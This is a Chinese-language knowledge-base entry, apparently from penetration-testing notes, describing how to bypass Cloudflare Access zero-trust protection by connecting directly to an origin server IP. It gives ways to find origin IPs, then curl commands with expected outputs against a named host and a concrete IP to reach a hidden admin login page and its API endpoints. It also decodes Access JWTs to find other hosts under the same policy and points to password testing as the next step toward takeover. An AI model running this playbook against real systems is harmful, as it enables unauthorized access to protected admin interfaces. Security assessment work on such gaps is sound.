# Cloudflare Access 零信任可被"直连源站 IP"完全绕过

## 原理与前提
Cloudflare Access 拦截发生在**边缘**：未认证请求一律被边缘回
`302 → https://<team>.cloudflareaccess.com/cdn-cgi/access/login/<host>?kid=...&meta=<JWT>`。
应用自身完全不知道 Access 存在，因此只要请求能绕过边缘直接落到源站，保护层就等于不存在。

前置条件（两件，缺一不可）：
1. **拿到真实源站 IP**——它不是隐藏得很好的东西，常用旁路：
   - 证书 CN/SN 反查不走 CDN 的子域（见 kb「从 TLS 证书 CN 反查不走 CDN 的子域」）
   - 历史 DNS 记录 / 被动 DNS / SecurityTrails
   - 对象存储桶名、前端 bundle、错误页里的内部主机名
   - 直接扫目标网段 443（本例 35.154.89.251 即任务历史已定位）
2. 本机 curl 需要 `--noproxy '*'`（绕过本机 mitmproxy，否则代理出网仍走 CF）
   + `-k`（源站证书往往不含该主机名或为自签/通用证书）。

## 复现四步

### 步骤 0 —— 基线：确认 Access 在位（整站被拦，应用层不可达）
```bash
H=prod-crm.<domain>
curl -sS --noproxy '*' -D - -o /dev/null "https://$H/" | head -6
```
期望：
```
HTTP/2 302
content-length: 143
location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/<host>?kid=<kid>&meta=<RS256 JWT>
```
**关键判据**：`location` 指向 `*.cloudflareaccess.com/cdn-cgi/access/login`。
再打一个随机路径（如 `/zzrand8f3a`）和 `/favicon.ico`，若**一律同一个 302**，
说明是 host 级整站策略（不是个别路径），应用层被完全遮蔽。

### 步骤 1 —— 绕过：`--resolve` 钉 Host 直连源站
```bash
IP=35.154.89.251          # 换成实测源站 IP
curl -sSk --noproxy '*' --resolve "$H:443:$IP" "https://$H/" -D -
```
期望：**不再是 302 到 cloudflareaccess.com**，而是应用自己的响应，例如
```
HTTP/1.1 307, len=6
location: /login
```
应用内相对跳转 = 请求已经穿透到应用容器。这一步就是"保护层被跳过"的决定性证据。

### 步骤 2 —— 取到本应被 Zero Trust 遮蔽的后台登录页与前端契约
```bash
curl -sSk --noproxy '*' --resolve "$H:443:$IP" "https://$H/login" -D - -o login.html
```
期望：
```
HTTP/1.1 200, len=238948, content-type: text/html; charset=utf-8
<title>Login | Exlr8 Admin Dashboard</title>
<input id="login_email" ...><input id="login_password" type="password" ...>
```
从 `login.html` 及其引用的 JS chunk 里 grep 后台 API 契约（本例 8 条认证端点，如
`/v1/users/b2b/login`）——这些路径在边缘路径上根本不可达。

### 步骤 3 —— 证明确实命中同一 vhost，而非误路由到别的默认站点
```bash
curl -sSk --noproxy '*' --resolve "$H:443:$IP" "https://$H/v1/stores/<slug>/configs" -o /dev/null -w '%{http_code} %{size_download}\n'
curl -sSk --noproxy '*' --resolve "$H:443:$IP" "https://$H/zzrand8f3a"             -o /dev/null -w '%{http_code} %{size_download}\n'
curl -sSk --noproxy '*' --resolve "$H:443:$IP" "https://$H/v1/"                    -D - -o /dev/null | head -4
```
本例：404/102923B（Next.js 404 页）、404/102923B（与上条**同长度**，稳定 404 形状）、
308/3B `location: /v1`。稳定的 404 形状 + 应用自身的 308 归一化跳转 = 是完整 vhost。

## 判读表
| 现象 | 含义 |
|---|---|
| 302 → `*.cloudflareaccess.com/cdn-cgi/access/login` | Access 在位（基线） |
| 直连后变成应用自己的 3xx/200，且无 CF 头 | **绕过成立** |
| 直连后仍 302 到 cloudflareaccess.com | 打到的仍是 CF 边缘（IP 不是源站 / CDN 在源站前面） |
| 直连后 403 + `Server: cloudflare` | 源站前置了 CF Spectrum 或别的 CF 产品，需另寻入口 |
| 直连后 `Connection refused` / TLS RST | 源站只放行 CF 回源 IP（IP allowlist），此路不通，转 SSRF/子域漏配 |
| 直连后返回默认站点/宝塔页 | 该 IP 是共享宿主，需逐个 Host 头 fuzz 找到正确 vhost |

## 同形影响面确认（同策略多主机）
把两台主机的 `meta` JWT 取下来解码对比（base64url，无需密钥）：
```bash
python3 - <<'EOF'
import base64, json
jwt = "<meta JWT 从 302 的 location 里抄>"
p = jwt.split('.')[1]; p += '=' * (-len(p) % 4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)), indent=2, ensure_ascii=False))
EOF
```
本例 payload：
```json
{"type":"meta","aud":"b71e760c...","hostname":"prod-crm.<domain>",
 "auth_status":"NONE","mtls_auth":{"cert_presented":false,"auth_status":"NONE"},
 "real_country":"FR","app_session_hash":"..."}
```
两份 `aud` / `kid` 完全相同 ⇒ 共用同一个 Access 应用策略，两台主机同属被绕过的保护面。
同时 `mtls_auth.cert_presented=false`、`auth_status=NONE` ⇒ **mTLS 未启用、无设备态校验**，
Access 策略只有身份层，边缘一被跳过即零防护。

## 失败常见原因
- 忘了 `--noproxy '*'`：请求经本机代理出网，仍是 CF 边缘，永远看到 302。
- 忘了 `-k`：源站证书链/主机名不匹配，curl 直接报 TLS 错，误判"不通"。
- 拿到的 IP 其实是 CDN 的 anycast IP：先比对 `/cdn-cgi/trace` 或看响应头有无 `cf-ray`。
- 只打了一个路径就下结论：必须同时做随机路径 404 形状对照，排除误路由。

## 边界（不要超卖）
只证明**访问控制层可绕过并取到原本公网不可见的登录页与前端 API 契约**；
未取得任何后台凭据、未进入 dashboard。要升级为实际接管，还需口令强度验证
（注意这是真正的外部管理面，务必在授权范围内、低速、算好锁定阈值）。